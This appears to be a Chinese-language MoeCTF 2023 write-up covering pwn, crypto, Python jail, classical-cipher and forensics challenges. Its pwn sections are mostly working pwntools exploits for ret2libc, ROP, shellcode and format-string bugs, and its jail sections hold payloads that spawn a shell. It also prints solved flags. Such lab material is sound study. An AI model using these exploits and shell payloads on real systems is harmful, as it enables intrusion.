  puts("I hide the b4ckdoor..\n");
  puts("But..maybe libc can help u??\n");
  return read(0, buf, 0x100uLL);
}
```

根据题目意思还有程序逻辑，system函数被移除了，所以要到libc里面找

linux每次加载程序的时候libc的基地址都会改变，但是libc内的偏移是不变的，想要调用system这个函数，首先要泄露libc的基地址，然后根据偏移地址去拿到system，这时候可以构造一个这样的调用链puts_plt(puts_got) 把got表中的puts的位置打印出来， 然后用 puts_got 减去libc中基地址与puts的偏移关系，就能拿到libc的基地址，这时候我们需要再回到vuln function里面，再read一遍，用之前的libc_base + system偏移 以及 libc_base + bin/sh的偏移 把shell拿到

```python
from pwn import *

elf = context.binary = ELF('./pwn')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

ip = "192.168.1.111"
port = 63227

# p = process()
p = remote(ip,port)

line = p.recvuntil(b"I hide the b4ckdoor..\n"); print(line)
line = p.recvline(); print(line)
line = p.recvuntil(b"But..maybe libc can help u??\n"); print(line)
line = p.recvline(); print(line)

puts_got = elf.got['puts'] # got 表中的 puts地址
puts_plt = elf.plt['puts'] # plt
gadget_address = 0x40117e  # pop rdi; ret

payload = b'A' * (80 + 8)  # offset r
payload += p64(gadget_address)  # pop rdi; ret
payload += p64(puts_got)  # puts_plt(put_gots)
payload += p64(puts_plt)  # puts(put_gots) 打印put_got的地址
payload += p64(0x4011E8)

p.sendline(payload)

# 接收泄露的地址
leaked_puts = u64(p.recvline().strip().ljust(8, b'\x00'))
print(f"Leaked puts address: {hex(leaked_puts)}")

# 计算libc的基址
put_offset = libc.symbols['puts']
libc_base = leaked_puts - put_offset
print(f"Libc base address: {hex(libc_base)}")

# gdb.attach(p)

###################################################################################
# 重新回到vuln 然后再read一遍，有了libc的基址 就能根据偏移拿到system /bin/sh
line = p.recvuntil(b"I hide the b4ckdoor..\n"); print(line)
line = p.recvline(); print(line)
line = p.recvuntil(b"But..maybe libc can help u??\n"); print(line)
line = p.recvline(); print(line)

system = libc_base + libc.symbols['system'] #system实际地址
binsh = libc_base + next(libc.search(b'/bin/sh')) # /bin/sh 实际地址
ret_address = 0x40101a # ret
gadget_address = 0x40117e # pop rdi ret

payload = b'a' * (80 + 8) # offset r
payload += p64(ret_address) # ret
payload += p64(gadget_address) # pop rdi ret
payload += p64(binsh)
payload += p64(system)

p.sendline(payload)

p.interactive()
```

```
moectf{zqCYX9rID5N8EvdK6cRpjzxGiKua-j6-}
```

## ret2syscall

64位 syscall会根据rax的值去调用系统，其中有个execve的函数能够执行shell命令，编号是59。

用法是先设置rax的值为59来选择execve这个函数

然后设置rdi rsi rdx 三个寄存器传递/bin/ sh null null三个参数过去

最后syscall就好了

32位和64位不同的是传参的调用约定和编号

<https://www.yuque.com/cyberangel/rg9gdm/iszq8p>

<https://publicki.top/old/syscall.html#x86_64-64_bit>

```python
from pwn import *

elf = context.binary = ELF('./ret2syscall')

ip = "192.168.129.194"
port = 57614

# p = process()
p = remote(ip,port) #

line = p.recvline() ; print(line) # Can you make a syscall?

syscall_addr = 0x401185
pop_rax_ret = 0x40117e
pop_rdi_ret = 0x401180
pop_rsi_ret = 0x401182
pop_rdx_ret = 0x401183
pop_rsi_rdx_ret = 0x401182
binsh = 0x404040

payload = flat(
    [
        b'a' * (64 + 8), # offset r
        pop_rax_ret, 59, # execve("/bin/sh" , NULL , NULL)
        pop_rdi_ret, binsh ,
        pop_rsi_rdx_ret , 0 , 0 ,
        syscall_addr
    ]
)

p.sendline(payload)

p.interactive()
```

```
moectf{3e8lLsjSF62Ebm55dV_11iZHHp7TFVUZ}
```

## shellcode_level2

这里如果输入数据的第一个字节不为0的话，test al al 会将zf寄存器设置成1，然后会jz初始化我输入的数据，所以只需要保证第一个字节是0x00就好了

```
lea     rax, [rbp+s]
movzx   eax, byte ptr [rax]
test    al, al
jz      short loc_125D
```

```
lea     rax, [rbp+s]
mov     edx, 64h ; 'd'  ; n
mov     esi, 0          ; c
mov     rdi, rax        ; s
call    _memset
```

```
loc_125D:
lea     rax, [rbp+s]
add     rax, 1
mov     [rbp+var_78], rax
mov     rdx, [rbp+var_78]
mov     eax, 0
call    rdx
mov     eax, 0
mov     rdx, [rbp+var_8]
sub     rdx, fs:28h
jz      short locret_128D
```

```python
from pwn import *

ip = "192.168.129.194"
port = 63480
p = remote(ip, port)
context(arch='amd64', os='linux')
# p = process("./shellcode_level2")

shellcode = asm(shellcraft.sh())
shellcode = b'\x00' + shellcode
payload = shellcode # #

p.sendline(payload)

p.interactive()
```

```
moectf{5WxAPxrGkQOTgaLi3fXkBZV8IKQEDBPF}
```

## uninitialized_key_plus

和uninitialized_key类似，区别在get_name函数那是scanf %24s，然后位置有些不太一样ida里面看内存布局算一下就好了

```
from pwn import *

ip = "192.168.129.194"
port = 49771
p = remote(ip, port)
# p = process("./uninitialized_key_plus")

line = p.recvline(); print(line) # Welcome to Moectf 2023.
line = p.recvline(); print(line) # Do you know stack?
line = p.recvline(); print(line) # Please input your name:

payload = b'A' * 20
payload += p32(114514) # 转四字节
p.sendline(payload)

line = p.recvline(); print(line) # Your name is %s.\n
line = p.recvline(); print(line) # Please input your key:

p.sendline(b'=')

p.interactive()
```

```
moectf{HEPwrkfbVLeO2t_8ea0K6PipJiGm2DQP}
```

## format_level1[补]

格式化字符串修改 dragon.HP 就好了，修改pwner的atk 字符串会长一些，输入长度不够

```python
from pwn import *
from LibcSearcher import *

context(os='linux',arch='i386',log_level='debug')
elf = context.binary = ELF('./format_level1')
libc = elf.libc

is_debug = 0

if(is_debug):
    p = process()
else:
    ip = "192.168.1.101"
    port = 54822
    p = remote(ip,port)

# gdb.attach(p)
g = lambda x: gdb.attach(x)

# send() sendline() sendafter() sendlineafter()
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x,y: p.sendafter(x,y)
sla = lambda x,y: p.sendlineafter(x,y)

# recv() recvline() recvuntil()
r = lambda x: p.recv(x)
rl = lambda : p.recvline()
ru = lambda x: p.recvuntil(x)

r_leek_libc_64 = lambda : u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
r_leek_libc_32 = lambda : u32(p.recvuntil(b'\xf7')[-4:])

sl(b'3')

# g(p)

payload = fmtstr_payload(7,{0x804c00c:1})

sa("Input what you want to talk: \n",payload)
sl(b'1')

p.interactive()
```

## little_canary[补]

第一次read 覆盖canary的低位00把canary打印出来，然后带上canary打ret2libc ，题目没有给libc，所以要用libcsearcher一下

ret2libc的话，构造一个 puts_plt(puts_got)的函数调用去打印一个libc的地址，算出libc_base后，libc中有binsh字符和system函数，就可以构造一个system(/bin/sh)的函数调用

```python
from pwn import *
from LibcSearcher import *

context(os='linux',arch='amd64',log_level='debug')
elf = context.binary = ELF('./little_canary')
libc = elf.libc

is_debug = 0

if(is_debug):
    p = process()
else:
    ip = "192.168.1.101"
    port = 64352
    p = remote(ip,port)

# gdb.attach(p)
g = lambda x: gdb.attach(x)

# send() sendline() sendafter() sendlineafter()
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x,y: p.sendafter(x,y)
sla = lambda x,y: p.sendlineafter(x,y)

# recv() recvline() recvuntil()
r = lambda x: p.recv(x)
rl = lambda : p.recvline()
ru = lambda x: p.recvuntil(x)

r_leek_libc_64 = lambda : u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
r_leek_libc_32 = lambda : u32(p.recvuntil(b'\xf7')[-4:])

payload = b'a' * (0x50 - 8 + 1)

sa("What's your name?\n",payload)

r(len(payload))
leak_canary = b'\x00' + r(7)
success(leak_canary)

rdi = 0x0000000000401343
payload = flat([
    b'a' * (0x50 - 8),leak_canary,b'a' * 8,
    rdi,elf.got['puts'],elf.plt['puts'],
    elf.sym['main']

])

sa(b"I put a canary on my stack!\n",payload)

leak_addr = u64(ru(b'\x7f')[-6:].ljust(8,b'\x00'))
# libc_base = leak_addr - libc.sym['puts']
libc = LibcSearcher('puts',leak_addr)
libc_base = leak_addr - libc.dump('puts')

success(f"libc_base -> {hex(libc_base)}")

ret = 0x000000000040101a
# system = libc_base + libc.sym['system']
# binsh = libc_base + next(libc.search(b'/bin/sh'))

system = libc_base + libc.dump('system')
binsh = libc_base + libc.dump("str_bin_sh")

payload = flat([
    b'a' * (0x50 - 8),leak_canary,b'a' * 8,
    ret,rdi,binsh,system

])

sa("What's your name?\n",payload)
sa(b"I put a canary on my stack!\n",payload)

p.interactive()
```

## rePWNse[补]

题目中有给 设置好的execve的模板，有pop rdi ret的gadget，但是没有binsh字符串，需要在makebinsh中构造一个binsh字符串。

这个makebinsh函数第一眼看觉得挺复杂的，但是细看会发现就是一个一元一次方程的约束求解，其中有一些 strncat((char *)s, &src[v7[1]], 1uLL); 通过v7[i] 来做下标的表达式，是可以直接看出v7[i]的值。

```python
__int64 makebinsh()
{
  unsigned int v0; // eax
  int v1; // eax
  int v2; // eax
  int v3; // eax
  int v4; // eax
  int v5; // eax
  int v7[8]; // [rsp+0h] [rbp-70h] BYREF
  char src[64]; // [rsp+20h] [rbp-50h] BYREF
  void *s; // [rsp+60h] [rbp-10h]
  int i; // [rsp+6Ch] [rbp-4h]

  strcpy(src, "/abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ");
  s = malloc(8uLL);
  memset(s, 0, 8uLL);
  v0 = time(0LL);
  srand(v0);
  puts("Input seven single digits:");
  for ( i = 0; i <= 6; ++i )
    __isoc99_scanf("%d", &v7[i]);
  if ( v7[3] * v7[1] == 10 * v7[4] + v7[5] )
  {
    strncat((char *)s, src, 1uLL);
  }
  else
  {
    v1 = rand();
    strncat((char *)s, &src[(int)(53.0 * ((double)v1 / 2147483647.0))], 1uLL);
  }
  if ( v7[5] == v7[6] + 1 )
  {
    strncat((char *)s, &src[2], 1uLL);
  }
  else
  {
    v2 = rand();
    strncat((char *)s, &src[(int)(53.0 * ((double)v2 / 2147483647.0))], 1uLL);
  }
  strncat((char *)s, &src[v7[1]], 1uLL);
  if ( v7[1] == v7[3] )
  {
    strncat((char *)s, &src[14], 1uLL);
  }
  else
  {
    v3 = rand();
    strncat((char *)s, &src[(int)(53.0 * ((double)v3 / 2147483647.0))], 1uLL);
  }
  strncat((char *)s, &src[v7[6]], 1uLL);
  if ( v7[0] == v7[2] )
  {
    strncat((char *)s, &src[19], 1uLL);
  }
  else
  {
    v4 = rand();
    strncat((char *)s, &src[(int)(53.0 * ((double)v4 / 2147483647.0))], 1uLL);
  }
  if ( v7[3] - v7[4] == v7[0] )
  {
    strncat((char *)s, &src[8], 1uLL);
  }
  else
  {
    v5 = rand();
    strncat((char *)s, &src[(int)(53.0 * ((double)v5 / 2147483647.0))], 1uLL);
  }
  printf("Here's the string:%s\n", (const char *)s);
  printf("The address is:%p\n", s);
  return 0LL;
}
```

大约是这些约束，算了一下 得出的v7[]的结果是 1919810

```python
str = "/abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"

result = ""

# v7[3] * v7[1] == 10 * v7[4] + v7[5]
result += str[0]

# v7[5] == v7[6] + 1
result += str[2]

# strncat((char *)s, &src[v7[1]], 1uLL); v7[1] == 9
# print(str.find('i'))
result += str[str.find('i')]

# v7[1] == v7[3] v7[3] == 9
result += str[14]

# strncat((char *)s, &src[v7[6]], 1uLL); v7[6] == 0
result += str[0]

# v7[0] == v7[2]
result += str[19]

# v7[3] - v7[4] == v7[0]
result += str[8]

print(result)
```

exp

```python
from pwn import *
from LibcSearcher import *

context(os='linux',arch='amd64',log_level='debug')
elf = context.binary = ELF('./rePWNse')
libc = elf.libc

is_debug = 0

if(is_debug):
    p = process()
else:
    ip = "192.168.1.102"
    port = 49704
    p = remote(ip,port)

# gdb.attach(p)
g = lambda x: gdb.attach(x)

# send() sendline() sendafter() sendlineafter()
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x,y: p.sendafter(x,y)
sla = lambda x,y: p.sendlineafter(x,y)

# recv() recvline() recvuntil()
r = lambda x: p.recv(x)
rl = lambda : p.recvline()
ru = lambda x: p.recvuntil(x)

r_leek_libc_64 = lambda : u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
r_leek_libc_32 = lambda : u32(p.recvuntil(b'\xf7')[-4:])

ru("Input seven single digits:\n")

v7 = [None] * 7
v7[0] = 1
v7[1] = 9
v7[2] = 1
v7[3] = 9
v7[4] = 8
v7[5] = 1
v7[6] = 0

for i in range(7):
    sl(str(v7[i]).encode())

ru("The address is:")
binsh = int(rl()[:-1],16)
success(hex(binsh))

rdi = 0x000000000040168e
execve = 0x40129B

payload = flat([
    b'a' * (0x40 + 0x8),
    rdi,binsh,execve
])

s(payload)

p.interactive()
```

## shellcode_level3[补]

gets(code) 输入的位置，只有前五个字节有可执行的权限，有一个backdoor function，jmp 过去就好了， jmp的字节码是e9，相对寻址(rip) 后面跟的是一个偏移地址，算一下code的地址到backdoor的偏移是多少，转换成补码就好了，注意一下端序是小端序

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  puts("5 bytes ni neng miao sha wo?");
  mprotect(&GLOBAL_OFFSET_TABLE_, 0x1000uLL, 7);
  gets(&code);
  memset(&unk_40408E, 0, 0xF72uLL);
  ((void (*)(void))code)();
  return 0;
}
```

```c
int givemeshell()
{
  return system("/bin/sh");
}
```

```python
from pwn import *
from LibcSearcher import *

context(os='linux',arch='amd64',log_level='debug')
elf = context.binary = ELF('./shellcode_level3')
libc = elf.libc

is_debug = 0

if(is_debug):
    p = process()
else:
    ip = "192.168.94.193"
    port = 57295
    p = remote(ip,port)

# gdb.attach(p)
g = lambda x: gdb.attach(x)

# send() sendline() sendafter() sendlineafter()
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x,y: p.sendafter(x,y)
sla = lambda x,y: p.sendlineafter(x,y)

# recv() recvline() recvuntil()
r = lambda x: p.recv(x)
rl = lambda : p.recvline()
ru = lambda x: p.recvuntil(x)

r_leek_libc_64 = lambda : u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
r_leek_libc_32 = lambda : u32(p.recvuntil(b'\xf7')[-4:])

# 40408E - 4011D6 = 11960 # -11960的补码是 48d1ffff, 小端序
shellcode = b"\xe9\x48\xd1\xff\xff"
sl(shellcode)

p.interactive()
```

## changeable_shellcode [补]

有一个filter函数，把syscall给过滤了，那能不能在shellcode中，造一个syscall出来？

```c
void __cdecl filter(char *buf, int len)
{
  int i; // [rsp+1Ch] [rbp-4h]

  for ( i = 0; i < len - 1; ++i )
  {
    if ( buf[i] == 15 && buf[i + 1] == 5 )
    {
      puts("Is that 'syscall'?");
      buf[i] = 0;
      buf[i + 1] = 0;
      puts("Oh, nothing.");
    }
  }
}
```

b’\x0f\x00’，把\x00修改成 05就是syscall的字节码了，这个偏移可以通过字符串长度来算，因为00是在结尾的 len -1 就是偏移了

```python
from pwn import *
from LibcSearcher import *

context(os='linux',arch='amd64',log_level='debug')
elf = context.binary = ELF('./shellcode')
libc = elf.libc

is_debug = 1

if(is_debug):
    p = process()
else:
    ip = "192.168.94.193"
    port = 54025
    p = remote(ip,port)

# gdb.attach(p)
g = lambda x: gdb.attach(x)

# send() sendline() sendafter() sendlineafter()
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x,y: p.sendafter(x,y)
sla = lambda x,y: p.sendlineafter(x,y)

# recv() recvline() recvuntil()
r = lambda x: p.recv(x)
rl = lambda : p.recvline()
ru = lambda x: p.recvuntil(x)

r_leek_libc_64 = lambda : u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
r_leek_libc_32 = lambda : u32(p.recvuntil(b'\xf7')[-4:])

ru("Please input your shellcode: \n")

shellcode1 = asm('''
mov rax,0x68732f6e69622f
push rax
push rsp
pop rdi
xor esi,esi
xor edx,edx
push 0x3b
pop rax
'''
)

shellcode1 += b'\x0f\x00'

print(len(shellcode1))
print(shellcode1[21])

shellcode2 = asm(
    """
    mov al, 0x05
    mov [0x114514020], al
    """
)

payload = shellcode2 + shellcode1

print(len(payload))
print(payload[len(payload) - 1])

# g(p)
s(payload)

p.interactive()
```

## format_level2[补]

got表不可改，有一个cat flag的backdoor函数，先用格式化字符串泄露一个栈相关的地址，利用偏移算出main的返回地址，然后把main的返回地址的低位修改成backdoor的低位，这样就能jmp到backdoor上了

```python
from pwn import *
from LibcSearcher import *

context(os='linux',arch='i386',log_level='debug')
elf = context.binary = ELF('./format_level2')
libc = elf.libc

is_debug = 0

if(is_debug):
    p = process()
else:
    ip = "192.168.94.193"
    port = 51366
    p = remote(ip,port)

# gdb.attach(p)
g = lambda x: gdb.attach(x)

# send() sendline() sendafter() sendlineafter()
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x,y: p.sendafter(x,y)
sla = lambda x,y: p.sendlineafter(x,y)

# recv() recvline() recvuntil()
r = lambda x: p.recv(x)
rl = lambda : p.recvline()
ru = lambda x: p.recvuntil(x)

r_leek_libc_64 = lambda : u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
r_leek_libc_32 = lambda : u32(p.recvuntil(b'\xf7')[-4:])

sl("3")
s("%p")

ru("You said: \n")
leak_addr = int(ru('But')[:-3], 16)
ret_addr = leak_addr + 64

success(hex(ret_addr))

# 08049317
payload = b"%23p%10$hhn".ljust(12, b'a') + p32(ret_addr)

sl("3")
s(payload)

payload = b"%147p%10$hhn".ljust(12, b'a') + p32(ret_addr + 1)

sl("3")
s(payload)

sl("4")

p.interactive()
```

# CRYPTO

## Crypto 入门指北

去查询了一下指北里面的信息

欧拉函数 的定义是小于等于n和n互质数的个数，n是质数的时候则为n-1

然后 ax mod b = 1的时候，x则称作a mod b的逆元，是a的倒数

所以d = pow(e, -1, phi)这个是这么来的

得到私钥后就直接解密拿到flag

```python
from Crypto.Util.number import * # 一个非常好用的crypto库

p = 0xe82a76eeb5ac63e054128e040171630b993feb33e0d3d38fbb7c0b54df3a2fb9b5589d1205e0e4240b8fcb4363acaa4c3c44dd6e186225ebf3ce881c7070afa7
q = 0xae5c2e450dbce36c8d6d1a5c989598fc01438f009f9b4c29352d43fd998d10984d402637d7657d772fb9f5e4f4feee63b267b401b67704979d519ad7f0a044eb
c = 0x4016bf1fe655c863dd6c08cbe70e3bb4e6d4feefacaaebf1cfa2a8d94051d21e51919ea754c1aa7bd1674c5330020a99e2401cb1f232331a2da61cb4329446a17e3b9d6b59e831211b231454e81cc8352986e05d44ae9fcd30d68d0ce288c65e0d22ce0e6e83122621d2b96543cec4828f590af9486aa57727c5fcd8e74bd296
e = 65537
n = p*q
phi = (p-1) * (q-1) # 你知道什么是 欧拉函数吗 [1]
d = pow(e, -1, phi) # 什么是乘法逆元？ [2]
m = pow(c,d,n)
print(long_to_bytes(m))
```

## baby_e

# Jail

jail挺好玩的，思路开阔了很多

参考的这个文章学习的<https://zhuanlan.zhihu.com/p/578966149>

## Jail lavel 0

```python
print("Welcome to the MoeCTF2023 Jail challenge.It's time to work on this calc challenge.")
print("Enter your expression and I will evaluate it for you.")
user_input_data = input("> ")
print('calc Answer: {}'.format(eval(user_input_data)))
```

可以用__ import __来导入os模块使用system来执行系统命令,import魔术方法使用import导入模块的时候，会调用import魔术方法。import魔术方法可以用来动调加载模块

```python
__import__('os').system('sh')
```

flag{0dAAkA3NNdFaoIDhHrqY35M60amn3_Cs}

## Jail lavel 1

这里多了个长度限制，lv0的payload用不了

```python
print("Welcome to the MoeCTF2023 Jail challenge level1.It's time to work on this calc challenge.")
print("Enter your expression and I will evaluate it for you.")
user_input_data = input("> ")
if len(user_input_data)>12:
  print("Oh hacker! Bye~")
  exit(0)
print('calc Answer: {}'.format(eval(user_input_data)))
```

网上搜到有个思路是二次传参，exec(input())但是超了一个字符

有个breakpoint()函数，可以打开一个叫pdb(python debugger)的调试器，这个调试器可以执行python代码，还有打断点调试代码

进入后用第一题的__ import __ (‘os’).system(‘sh’)就能打开一个终端，然后 cat flag拿到flag

flag{Wk1Sp0Q4gA6at3kySUmJhtdZq_AitxwJ}

## Jail lavel 2

这里加了个长度限制

```python
print("Welcome to the MoeCTF2023 Jail challenge level1.It's time to work on this calc challenge.")
print("Enter your expression and I will evaluate it for you.")
user_input_data = input("> ")
if len(user_input_data)>6:
  print("Oh hacker! Bye~")
  exit(0)
print('calc Answer: {}'.format(eval(user_input_data)))
```

可以使用help()函数 查看sys模块，sys模块下有个: 可以传递参数过去当shell命令执行

```bash
help()
sys
!
cat flag
```

flag{iQR2CFeLlJ8Hi8ydPGs-HVHXSmGiQxwP}

## Jail Level 3 [未解决]

长度不超过12 且不可用breakpoint ,hint中help被禁用

```python
import re
BANLIST = ['breakpoint']
BANLIST_WORDS = '|'.join(f'({WORD})' for WORD in BANLIST)
print("Welcome to the MoeCTF2023 Jail challenge.It's time to work on this calc challenge.")
print("Enter your expression and I will evaluate it for you.")
user_input_data = input("> ")
if len(user_input_data)>12:
  print("Oh hacker! Bye~")
  exit(0)
if re.findall(BANLIST_WORDS, user_input_data, re.I):
  raise Exception('Blacklisted word detected! you are hacker!')
print('Answer result: {}'.format(eval(user_input_data)))
```

## Jail Level 4

是一个不断循环 的eval(input)，python2.7环境的

```python
__import__('os').system('sh')
```

拿到flag flag{MvhG6P0cpa4yavJzq6gcJAYgGfNSi5yZ}

## Leak Leval 0

```python
fake_key_into_local_but_valid_key_into_remote = "moectfisbestctfhopeyoulikethat"
print("Hey Guys,Welcome to the moeleak challenge.Have fun!.")
print("| Options: | [V] uln | [B] ackdoor ")
        def func_filter(s):
        not_allowed = set('vvvveeee') return any(c in not_allowed
            for c in s)
        while (1):
            challenge_choice = input(">>> ").lower().strip()
        if challenge_choice == 'v':
        code = input("code >> ") if (len(code) > 9):
            print("you're hacker!")
        exit(0) if func_filter(code):
        print("Oh hacker! byte~") exit(0) print(eval(code)) elif challenge_choice == 'b':
        print("Please enter the admin key") key = input("key >> ") if (key == fake_key_into_local_but_valid_key_into_remote):
            print("Hey Admin,please input your code:")
        code = input("backdoor >> ") print(eval(code))
        else :
            print("You should select valid choice!")
```

vuln 9的长度可以用globals() 将真正的key给找出来，然后用backdoor执行代码

```
globals() #找到了key 'key_6366a131649a4e9b': '4e86eda06366a131649a4e9be1a9f217'
4e86eda06366a131649a4e9be1a9f217
__import__('os').system('sh')
cat flag
```

```
flag{GjyJBWFLfQoLO8qiZpIMjKQEjl-MBKnq}
```

# Classical Crypto

## ezrot

```
@64E7LC@Ecf0:D0;FDE020D:>!=60=6EE6C0DF3DE:EFE:@?04:!96C0tsAJdEA6d;F}%0N
```

查询了一下rot编码的原理，原理是将字符的ascii往前推

<https://www.qqxiuzi.cn/bianma/ROT5-13-18-47.php> 使用这里的rot47拿到flag，少了个m需要补充一下

```
moectf{rot47_is_just_a_simPle_letter_substitution_ciPher_EDpy5tpe5juNT_}
```

## 可可的新围墙

搜索围墙这个词，搜到了栅栏密码

```
mt3_hsTal3yGnM_p3jocfFn3cp3_hFs3c_3TrB__i3_uBro_lcsOp}e{ciri_hT_avn3Fa_j
```

<http://www.atoolbox.net/Tool.php?Id=777> 在线解密

```
moectf{F3nc3_ciph3r_shiFTs_3ach_l3TT3r_By_a_Giv3n_nuMB3r_oF_plac3s_Ojpj}
```

## 皇帝的新密码

观察长度，字符结构，像是将每个字符的ascii偏移n位，搜索到了凯撒密码

```
tvljam{JhLzhL_JPwoLy_Pz_h_cLyF_zPtwPL_JPwoLy!_ZmUVUA40q5KbEQZAK5Ehag4Av}
```

<https://www.lddgo.net/encrypt/caesar-cipher> 偏移7

```
moectf{CaEsaE_CIphEr_Is_a_vErY_sImpIE_CIphEr!_SfNONT40j5DuXJSTD5Xatz4To}
```

## 不是“皇帝的新密码”

这个题好坑啊，这里这个md5是key的md5，不是flag的md5，但是上面写着md5 of flag，我解了半天出不来，想来想去也不是代码逻辑有问题，弄了几组数据进去，脚本都没有问题。

密文看起来像是每位都偏移了n位，明文前六位是moectf，然后跑了一下脚本发现每位偏移都不太一样，也没有什么规律。后面发现是维吉尼亚密码

```
scsfct{wOuSQNfF_IWdkNf_Jy_o_zLchmK_voumSs_zvoQ_loFyof_FRdiKf_4i4x4NLgDn}

md5 of flag (utf-8) `ea23f80270bdd96b5fcd213cae68eea5`
```

网上查询到，维吉尼亚密码首先要确定key的长度，算出来是7，然后前六位moectf算出前六位key，爆破第七位和md5比较拿到key解密flag

```python
import hashlib

def virginiaCrack(cipherText,key): # 解密函数
    length = getKeyLen(cipherText) #得到密钥长度
    # key = getKey(cipherText,length) #找到密钥
    for i in string.ascii_letters:
        key = "moectf" + i
        keyStr = ''
        for k in key:
            keyStr+=k
        print('the key:',keyStr)
        plainText = ''
        index = 0
        for ch in cipherText:
                c = chr((ord(ch)-ord(key[index%length]))%26+97)
                plainText += c
                index+=1
        print(plainText)
        return plainText

# 根据明文和密文偏移关系求前面的key
def vigenere_key(plaintext, ciphertext):
    alphabet = "abcdefghijklmnopqrstuvwxyz"
    key = ''
    for p, c in zip(plaintext, ciphertext):
        p_idx = alphabet.index(p)
        c_idx = alphabet.index(c)

        k_idx = (c_idx - p_idx) % 26
        key += alphabet[k_idx]
    return key

#解密
def vigenere_decrypt_extended(ciphertext, key):
    alphabet = "abcdefghijklmnopqrstuvwxyz"
    plaintext = ''

    key = key.lower()
    key_expanded = (key * (len(ciphertext) // len(key) + 1))[:len(ciphertext)]
    key_index = 0

    for c in ciphertext:
        if c in alphabet:
            k = key_expanded[key_index]
            c_idx = alphabet.index(c)
            k_idx = alphabet.index(k)

            p_idx = (c_idx - k_idx) % 26
            plaintext += alphabet[p_idx]

            key_index += 1
        else:
            plaintext += c

    return plaintext

def md5_hash(text):
    return hashlib.md5(text.encode()).hexdigest()

plaintext_prefix = "moectf"
ciphertext_prefix = "scsfct"
md5_target = "ea23f80270bdd96b5fcd213cae68eea5"
ciphertext = "scsfct{wOuSQNfF_IWdkNf_Jy_o_zLchmK_voumSs_zvoQ_loFyof_FRdiKf_4i4x4NLgDn}"

#前六位key
key_prefix = vigenere_key(plaintext_prefix, ciphertext_prefix)

#爆破第七位key
key_candidates = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
for candidate in key_candidates:
    test_key = key_prefix + candidate
    decrypted_text = vigenere_decrypt_extended(ciphertext_prefix, test_key)
    if md5_hash(decrypted_text) == md5_target:
        break

#解密
ciphertext_lower = ciphertext.lower()
decrypted_text_full = vigenere_decrypt_extended(ciphertext_lower, test_key)
decrypted_text_restored = ''.join(
    [decrypted_text_full[i] if c.islower() else decrypted_text_full[i].upper() for i, c in enumerate(ciphertext)])

print(decrypted_text_restored)
```

```
moectf{vIgENErE_CIphEr_Is_a_lIttlE_hardEr_thaN_caEsar_CIphEr_4u4u4EXfXz}
```

# web

# ai

## AI入门指北

在这找到不带gpu版本的安装命令 <https://pytorch.org/>

```
moectf{install_torch_torchvision_torchaudio}
```

# Forensics

## 随身携带的虚拟机

校园网好卡，附件下载了半天，解压后发现全是vmdk的文件

<https://blog.csdn.net/jcjic/article/details/118241188> 根据这篇文章创建了一个win10虚拟机然后导入vmdk进入了系统

发现有一个磁盘被bitlook锁住了，然后在回收站这发现了这个文件

```
BitLocker Drive Encryption recovery key

To verify that this is the correct recovery key, compare the start of the following identifier with the identifier value displayed on your PC.

Identifier:

	4DFEE901-55AC-43EB-96F4-FFE09609952A

If the above identifier matches the one displayed by your PC, then use the following key to unlock your drive.

Recovery Key:

	702801-061622-323125-555819-258544-713713-089331-406373

If the above identifier doesn't match the one displayed by your PC, then this isn't the right key to unlock your drive.
Try another recovery key, or refer to https://go.microsoft.com/fwlink/?LinkID=260589 for additional assistance.
```

解锁磁盘后发现flag.txt

```
bW9lY3Rme0JhczFjX0QxNWtfRjByM25zMWNzIX0=
```

base64解码获得flag

```
moectf{Bas1c_D15k_F0r3ns1cs!}
```

## 坚持访问的浏览器

查询资料后发现在 ~/.mozilla/firefox/…….. 下有个places.sqlite存储浏览器的历史记录和标签。

然后 moz_places表中存储网站url 标题等相关信息

在这个表中发现了<https://hymint.space/~koito/> 这个网站，尝试访问一下发现打开了，没什么功能

f12找到了flag

```
<!--
  I am always thinking about creating a flag that is safe enough.
  I came up with lots of ideas and moectf{Th15_iS_d3f1ni7e1y_1Ast_0NE_30a13cfb8426e919ecd4c5627cde4fa4}
  Next step is to hide it into this page!
-->
```

```
moectf{Th15_iS_d3f1ni7e1y_1Ast_0NE_30a13cfb8426e919ecd4c5627cde4fa4}
```

## 锁定起来的同人文

一开始不太懂dumpmem.raw和qaq.hc 是什么文件，搜索了一下后发现一个是内存镜像，一个是用VeraCrypt加密的文件。然后找到了这个内存软件

<https://github.com/volatilityfoundation/volatility3/>

```
volatility_2.6_win64_standalone.exe -f dumpmem.raw --profile Win2016x64_14393 filescan | findstr /R "txt png jpg gif zip rar 7z pdf doc"
```

找到一个key 0x958246a8c550 \Users\Administrator\Desktop\key_pixiv_id105614615.png ，但是dumpfile不下来，翻了很多issue还有试过换3,也是dump不下来

一开始考虑到图片下载网站略缩图的原因，可能我根据id搜下载下来的key不正确，最后dumpfile没有思路的时候，试了一下搜索下载当key，然后解出来了

<https://www.bilibili.com/read/cv3744376/> p站搜id的方法

<http://www.pixiv.net/member.php?id=105614615> 搜到了图片 解密了.hc文件

tmp目录下发现 history.db siyuan.db还有pandoc，搜了一下pandoc是一个文档转换的程序，siyuan是一个插件，在siyuan.db中的 block_fts_content中发现了.sy的文件名还有内容

NVXWKY3UMZ5VGMC7MQZTG4DMPFPUQMLEMRSW4IL5 这像是某种编码，根据搜索编码特征后，发现是base32

<https://www.lzltool.cn/Tools/Base32Decode>

解密后得到flag

```
moectf{S0_d33ply_H1dden!}
```

